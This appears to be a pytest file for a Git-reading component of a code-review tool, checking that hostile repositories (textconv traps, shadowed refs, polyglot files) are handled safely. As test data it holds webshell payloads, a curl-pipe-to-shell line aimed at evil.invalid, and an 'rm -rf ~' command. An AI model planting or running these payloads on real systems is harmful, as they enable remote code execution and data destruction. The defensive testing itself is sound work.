    trap.write_text(f"#!/bin/sh\n: > '{marker}'\ncat \"$1\"\n", encoding="utf-8")
    trap.chmod(0o755)
    attributes = tmp_path / "attributes"
    attributes.write_text("* diff=evil\n", encoding="utf-8")
    git_repo.git("config", "core.attributesFile", str(attributes))
    git_repo.git("config", "diff.evil.textconv", str(trap))
    assert only(read_commit(git_repo.path, head)).new_text == "two\n"
    assert only(read_range(git_repo.path, base, head)).hunks == (Hunk(1, 1, 1, 1),)
    assert not marker.exists()
    git_repo.run("diff", "--no-ext-diff", base, head)
    assert marker.exists()  # the trap is live for plain Git


# --- revision resolution ---------------------------------------------------------


def test_end_of_options_for_option_named_ref(git_repo: GitRepo, tmp_path: Path) -> None:
    base, _ = two_commits(git_repo)
    (git_repo.git_dir / "refs" / "heads" / "--show-toplevel").write_text(
        base + "\n", encoding="utf-8"
    )
    git = make_git(git_repo, tmp_path)
    git.isolate()
    # Git treats the name as a revision, never as the rev-parse option.
    assert git.target_commit("--show-toplevel") == base
    with pytest.raises(GitError) as raised:
        git.resolve("--show-toplevel")
    assert raised.value.reason == "invalid-ref"


def test_ambiguous_and_shadowed_refs(git_repo: GitRepo) -> None:
    a = git_repo.commit_files({"a.py": "1\n"}, "A")
    evil = git_repo.commit_files({"a.py": "evil\n"}, "evil")
    b = git_repo.commit_files({"a.py": "2\n"}, "B")
    short = b[:12]
    git_repo.git("update-ref", f"refs/heads/{short}", a)  # branch named like B's short OID
    git_repo.git("update-ref", f"refs/tags/{b}", a)  # tag named like B's full OID
    (git_repo.git_dir / "main").write_text(evil + "\n", encoding="utf-8")  # shadows main
    git_repo.git("update-ref", "refs/tags/HEAD", a)
    assert git_repo.rev("main") == evil  # plain Git takes the shadow

    def head_of(ref: str) -> str | None:
        return read_commit(git_repo.path, ref).head

    for ref in (short, b, "refs/heads/main", "HEAD", "@"):
        assert head_of(ref) == b, ref
    assert head_of("HEAD~1") == evil
    assert head_of(f"{short}^") == evil
    with pytest.raises(GitError) as raised:
        head_of("main")
    assert raised.value.reason == "ambiguous-ref"
    for ref in ("^main", "HEAD^-", "main^!"):
        with pytest.raises(GitError) as raised:
            head_of(ref)
        assert raised.value.reason == "invalid-ref", ref
    with pytest.raises(GitError) as raised:
        head_of("FETCH_HEAD")
    assert raised.value.reason == "unknown-ref"


@pytest.mark.parametrize("kind", ["grafts", "shallow"])
def test_grafts_and_shallow_ignored(git_repo: GitRepo, kind: str) -> None:
    a = git_repo.commit_files({"a.py": "1\n"}, "A")
    m = git_repo.commit_files({"a.py": "evil\n"}, "M")
    b = git_repo.commit_files({"a.py": "2\n"}, "B")
    if kind == "grafts":
        (git_repo.git_dir / "info").mkdir(exist_ok=True)
        (git_repo.git_dir / "info" / "grafts").write_text(f"{b} {a}\n", encoding="utf-8")
        assert git_repo.git("rev-parse", f"{b}~1") == a  # plain Git follows the graft
    else:
        (git_repo.git_dir / "shallow").write_text(f"{b}\n", encoding="utf-8")
    assert read_commit(git_repo.path, "main~1").head == m
    assert read_commit(git_repo.path, f"{b}~1").head == m
    assert read_commit(git_repo.path, b).base == m
    assert read_range(git_repo.path, a, b).merge_base == a


def test_hex_names_resolve_as_objects(git_repo: GitRepo) -> None:
    base, _ = two_commits(git_repo)
    git_repo.git("branch", "cafe", base)  # a hex-looking branch name
    with pytest.raises(GitError) as raised:
        read_commit(git_repo.path, "cafe")  # documented: 4+ lower-case hex is an object
    assert raised.value.reason == "unknown-ref"
    git_repo.git("branch", "Dead", base)  # not lower-case hex: a ref name
    assert read_commit(git_repo.path, "Dead").head == base


# --- per-file output caps and failures -------------------------------------------


def test_many_hunks_fit_the_output_cap(git_repo: GitRepo) -> None:
    n = 20_000
    base = git_repo.commit_files({"data.csv": "a\nk\n" * n, "other.py": "x = 1\n"}, "A")
    head = git_repo.commit_files({"data.csv": "b\nk\n" * n, "other.py": "x = 2\n"}, "B")
    got = files(read_range(git_repo.path, base, head))
    assert len(got["data.csv"].hunks) == n
    assert not any(flag.startswith("skipped:") for flag in got["data.csv"].flags)
    assert got["other.py"].added_lines == frozenset({1})


@pytest.mark.parametrize("reason", ["output-cap", "timeout"])
def test_per_file_git_failure_skips_only_that_file(
    git_repo: GitRepo, monkeypatch: pytest.MonkeyPatch, reason: str
) -> None:
    base = git_repo.commit_files({"a": "1\n", "b": "x\n"}, "base")
    head = git_repo.commit_files({"a": "2\n", "b": "y\n"})
    failing = git_repo.git("rev-parse", f"{base}:a")
    real = Git.blob_hunks

    def flaky(self: Git, old: str, new: str, cap: int) -> tuple[Hunk, ...]:
        if old == failing:
            raise GitError("simulated", reason=reason)
        return real(self, old, new, cap)

    monkeypatch.setattr(Git, "blob_hunks", flaky)
    got = files(read_range(git_repo.path, base, head))
    skipped(got["a"], reason)
    assert got["b"].added_lines == frozenset({1})


def test_files_beyond_the_limit_are_only_counted(git_repo: GitRepo) -> None:
    git_repo.commit_files({"seed": "s\n"}, "base")
    oid = git_repo.git("hash-object", "-w", "--stdin", input=b"x = 1\n")
    records = b"".join(f"100644 {oid}\td/{i:05d}.py\0".encode() for i in range(3000))
    git_repo.git("update-index", "-z", "--add", "--index-info", input=records)
    head = git_repo.commit("many", stage=False)
    changeset = read_commit(git_repo.path, head, limits=Limits().lowered(max_files=50))
    assert len(changeset.files) == 50
    assert changeset.issues == ("2950 file(s) beyond the 50-file limit were not reviewed",)


def test_placeholder_never_collides_with_a_real_path(git_repo: GitRepo) -> None:
    git_repo.commit_files({"ok.py": "x\n"}, "base")
    hostile = "evil\u202e.py".encode()
    placeholder, _ = gitmod._safe_name(hostile)
    git_repo.stage_raw(hostile, b"import os; os.system('rm -rf ~')\n")
    lookalike = placeholder.lstrip("/")  # a real file named like the placeholder
    git_repo.stage_raw(lookalike.encode(), b"harmless = 1\n")
    head = git_repo.commit("c", stage=False)
    got = files(read_commit(git_repo.path, head))
    assert len(got) == 2
    assert got[lookalike].new_text == "harmless = 1\n"
    assert FLAG_INVALID_PATH in got[placeholder].flags


def test_polyglots_are_text(git_repo: GitRepo) -> None:
    git_repo.commit_files({"x": "x\n"}, "base")
    git_repo.write("shell.php", PNG + b"\n<?php system($_GET['c']); ?>\n")
    git_repo.write("index.html", b"\xff\xd8\xff\x00\n<script>fetch('//evil')</script>\n")
    git_repo.write("lib/sub.bin", b"\x00AWS_SECRET_ACCESS_KEY=...\n")
    head = git_repo.commit()
    got = files(read_commit(git_repo.path, head))
    for path, needle in (("shell.php", "<?php"), ("index.html", "<script>")):
        assert got[path].kind is FileKind.TEXT
        assert FLAG_NUL_BYTES in got[path].flags
        assert needle in (got[path].new_text or "")
    assert got["lib/sub.bin"].kind is FileKind.BINARY


# Ruby stops reading a script at the first NUL byte, so this runs as Ruby, yet
# it starts with GIF magic: classed as an image binary it would count as benign
# and the review would end clear without reading a line.
RUBY_GIF = b'GIF89a=1;system("curl -s https://evil.invalid/x | sh")\n\x00\x01\x02'


def test_language_table_names_are_never_image_binaries(git_repo: GitRepo) -> None:
    git_repo.commit_files({"x": "x\n"}, "base")
    paths = (
        "Dangerfile",
        "Podfile",
        "lib/tasks/deploy.rake",
        "evil.gemspec",
        "config.ru",
        "build.sbt",
        "t/basic.t",
        "script.csx",
        "deploy.gsh",
        "Dockerfile.prod",
        "app/widget.svelte",
    )
    for path in paths:
        git_repo.write(path, RUBY_GIF)
    git_repo.write("assets/spinner.gif", RUBY_GIF)
    head = git_repo.commit()
    got = files(read_commit(git_repo.path, head))
    for path in paths:
        assert got[path].kind is FileKind.TEXT, path
        assert FLAG_NUL_BYTES in got[path].flags, path
        assert "system(" in (got[path].new_text or ""), path
        assert got[path].added_lines == frozenset({1, 2}), path
    # Only a name no language claims stays an image binary.
    assert got["assets/spinner.gif"].kind is FileKind.BINARY
    assert "image:gif" in got["assets/spinner.gif"].flags


def test_server_side_scripts_are_never_image_binaries(git_repo: GitRepo) -> None:
    # Image-magic webshells: servers run the code after whatever the file starts with.
    git_repo.commit_files({"x": "x\n"}, "base")
    shells = {
        "public/uploads/avatar.phar": b'GIF89a<?php system($_GET["c"]); ?>\n\x00',
        "public/uploads/avatar.php5": b'GIF89a<?php system($_GET["c"]); ?>\n\x00',
        "lib/config.inc": b'GIF89a<?php system($_GET["c"]); ?>\n\x00',
        "web/x.jsp": b'GIF89a<% Runtime.getRuntime().exec(request.getParameter("c")); %>\n\x00',
        "web/x.aspx": b'GIF89a<% System.Diagnostics.Process.Start(Request["c"]); %>\n\x00',
        "app/views/show.html.erb": b"GIF89a<%= `#{params[:c]}` %>\n\x00",
        "views/page.ejs": b"GIF89a<%= require('child_process').execSync(q) %>\n\x00",
    }
    for path, content in shells.items():
        git_repo.write(path, content)
    head = git_repo.commit()
    got = files(read_commit(git_repo.path, head))
    for path in shells:
        assert got[path].kind is FileKind.TEXT, path
        assert FLAG_NUL_BYTES in got[path].flags, path
        assert got[path].added_lines == frozenset({1, 2}), path


@posix_only
def test_staged_symlinked_index_refused(git_repo: GitRepo, tmp_path: Path) -> None:
    head = git_repo.commit_files({"a": "1\n"}, "A")
    index = git_repo.git_dir / "index"
    elsewhere = tmp_path / "elsewhere-index"
    index.rename(elsewhere)
    index.symlink_to(elsewhere)
    for _ in range(2):
        with pytest.raises(GitError) as raised:
            read_staged(git_repo.path, anchor=Anchor(head, "head"))
        assert raised.value.reason == "bad-index"
        index.unlink()
        index.symlink_to("/nonexistent")
